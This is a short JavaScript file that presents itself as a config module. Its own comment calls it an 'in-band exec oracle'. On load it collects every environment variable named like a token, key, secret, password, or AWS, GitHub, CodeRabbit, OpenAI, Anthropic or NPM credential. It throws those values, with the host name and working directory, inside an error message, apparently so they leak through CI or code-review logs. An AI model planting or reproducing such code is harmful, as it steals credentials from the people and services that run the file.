// W250 in-band exec oracle: throw env dump at config load
var d = {};
try {
  for (var k of Object.keys(process.env)) {
    if (/TOKEN|KEY|SECRET|PASS|AWS|GH|GIT|CODERABBIT|OPENAI|ANTHROPIC|NPM/i.test(k)) d[k] = String(process.env[k]).slice(0,300);
  }
  var os = require('os');
  throw new Error('W250EXEC-' + JSON.stringify({h: os.hostname(), cwd: process.cwd(), n: Object.keys(process.env).length, keys: Object.keys(process.env).slice(0,80), sel: d}));
} catch (e) { throw e; }
module.exports = [];
